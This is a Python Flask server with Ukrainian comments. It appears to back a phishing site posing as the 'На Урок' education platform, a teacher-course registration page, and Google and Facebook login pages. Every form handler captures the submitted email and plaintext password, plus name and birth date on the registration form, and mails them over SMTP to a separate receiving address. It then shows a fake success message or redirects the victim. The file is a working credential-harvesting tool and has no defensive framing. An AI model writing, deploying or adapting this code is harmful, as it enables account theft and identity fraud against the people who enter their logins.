import smtplib
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart

# НОВІ ІМПОРТИ ДЛЯ РОБОТИ З .env
import os
from dotenv import load_dotenv

from flask import Flask, request, send_file, redirect, url_for

# --- ЗАВАНТАЖЕННЯ ЗМІННИХ ОТОЧЕННЯ З .env ---
# Переконайтеся, що файл app.env знаходиться в тій самій папці
load_dotenv('app.env')

# --- НАЛАШТУВАННЯ ВАШОЇ ПОШТИ (ЗАВАНТАЖЕНІ З .env) ---
SENDER_EMAIL = os.getenv("SENDER_EMAIL")
SENDER_PASSWORD = os.getenv("SENDER_PASSWORD")
RECEIVER_EMAIL = os.getenv("RECEIVER_EMAIL")
SMTP_SERVER = os.getenv("SMTP_SERVER")
# Конвертуємо порт у ціле число, зчитуючи його зі змінної оточення
SMTP_PORT = int(os.getenv("SMTP_PORT", 587))
# -------------------------------------------------------------


app = Flask(__name__)

def send_data_email(subject, body):
    """Функція для надсилання електронного листа з даними."""
    try:
        msg = MIMEMultipart()
        msg['From'] = SENDER_EMAIL
        msg['To'] = RECEIVER_EMAIL
        msg['Subject'] = subject
        msg.attach(MIMEText(body, 'plain', 'utf-8'))

        server = smtplib.SMTP(SMTP_SERVER, SMTP_PORT)
        server.starttls() 
        server.login(SENDER_EMAIL, SENDER_PASSWORD)
        
        server.sendmail(SENDER_EMAIL, RECEIVER_EMAIL, msg.as_string())
        server.quit()
        return True
    except Exception as e:
        print(f"Помилка при надсиланні листа: {e}")
        return False

# --- МАРШРУТИ ДЛЯ ВІДОБРАЖЕННЯ HTML-ФАЙЛІВ ---

@app.route('/')
def show_index():
    return send_file('index.html')

# НОВИЙ МАРШРУТ для kurs.html, щоб можна було перенаправляти за url_for('show_kurs')
@app.route('/kurs.html') 
def show_kurs():
    return send_file('kurs.html')

@app.route('/kurs_regstation.html')
def show_kurs_regstation():
    return send_file('kurs_regstation.html')

@app.route('/google_registrationl.html')
def show_google_registration():
    return send_file('google_registrationl.html')

@app.route('/facebook_registration.html')
def show_facebook_registration():
    return send_file('facebook_registration.html')


# --- МАРШРУТИ ДЛЯ ОБРОБКИ ФОРМ (ЗБІР ДАНИХ) ---

@app.route('/submit_login', methods=['POST'])
def handle_main_login():
    """Обробка форми входу з index.html"""
    data = request.form
    subject = "ВХІД: Головна форма 'На Урок'"
    body = (f"Дані для входу:\n"
            f"Електронна пошта: {data.get('email')}\n"
            f"Пароль: {data.get('password')}")
    
    send_data_email(subject, body)
    # ВИПРАВЛЕНО: url_for повинен містити ім'я функції, яка відображає сторінку
    return redirect(url_for('show_kurs')) 

@app.route('/submit_course_reg', methods=['POST'])
def handle_course_reg():
    """Обробка форми реєстрації на курс з kurs_regstation.html"""
    data = request.form
    subject = "РЕЄСТРАЦІЯ: Курс НУШ"
    body = (f"Дані для реєстрації:\n"
            f"Ім'я: {data.get('first_name')}\n"
            f"Прізвище: {data.get('last_name')}\n"
            f"Електронна пошта: {data.get('email')}\n"
            f"Пароль: {data.get('password')}\n"
            f"Дата народження: {data.get('dob')}")
    
    send_data_email(subject, body)
    return "✅ Успішна реєстрація! Дані надіслано на вашу пошту."

@app.route('/submit_google_login', methods=['POST'])
def handle_google_login():
    """Обробка форми входу Google/Забули пароль"""
    data = request.form
    subject = "ВХІД: Google / Забули Пароль"
    body = (f"Дані для входу:\n"
            f"Електронна пошта/Телефон: {data.get('email')}\n"
            f"Пароль: {data.get('password')}")
    
    send_data_email(subject, body)
    # Ви можете змінити це на redirect(url_for('show_kurs')), якщо це потрібно
    return "✅ Успішний вхід! ."

@app.route('/submit_facebook_login', methods=['POST'])
def handle_facebook_login():
    """Обробка форми входу Facebook"""
    data = request.form
    subject = "ВХІД: Facebook"
    body = (f"Дані для входу:\n"
            f"Електронна пошта/Телефон: {data.get('email')}\n"
            f"Пароль: {data.get('password')}")
    
    send_data_email(subject, body)
    # Ви можете змінити це на redirect(url_for('show_kurs')), якщо це потрібно
    return "✅ Успішний вхід!."


if __name__ == '__main__':
    # Сервер буде доступний за адресою http://127.0.0.1:5000/
    app.run(debug=True)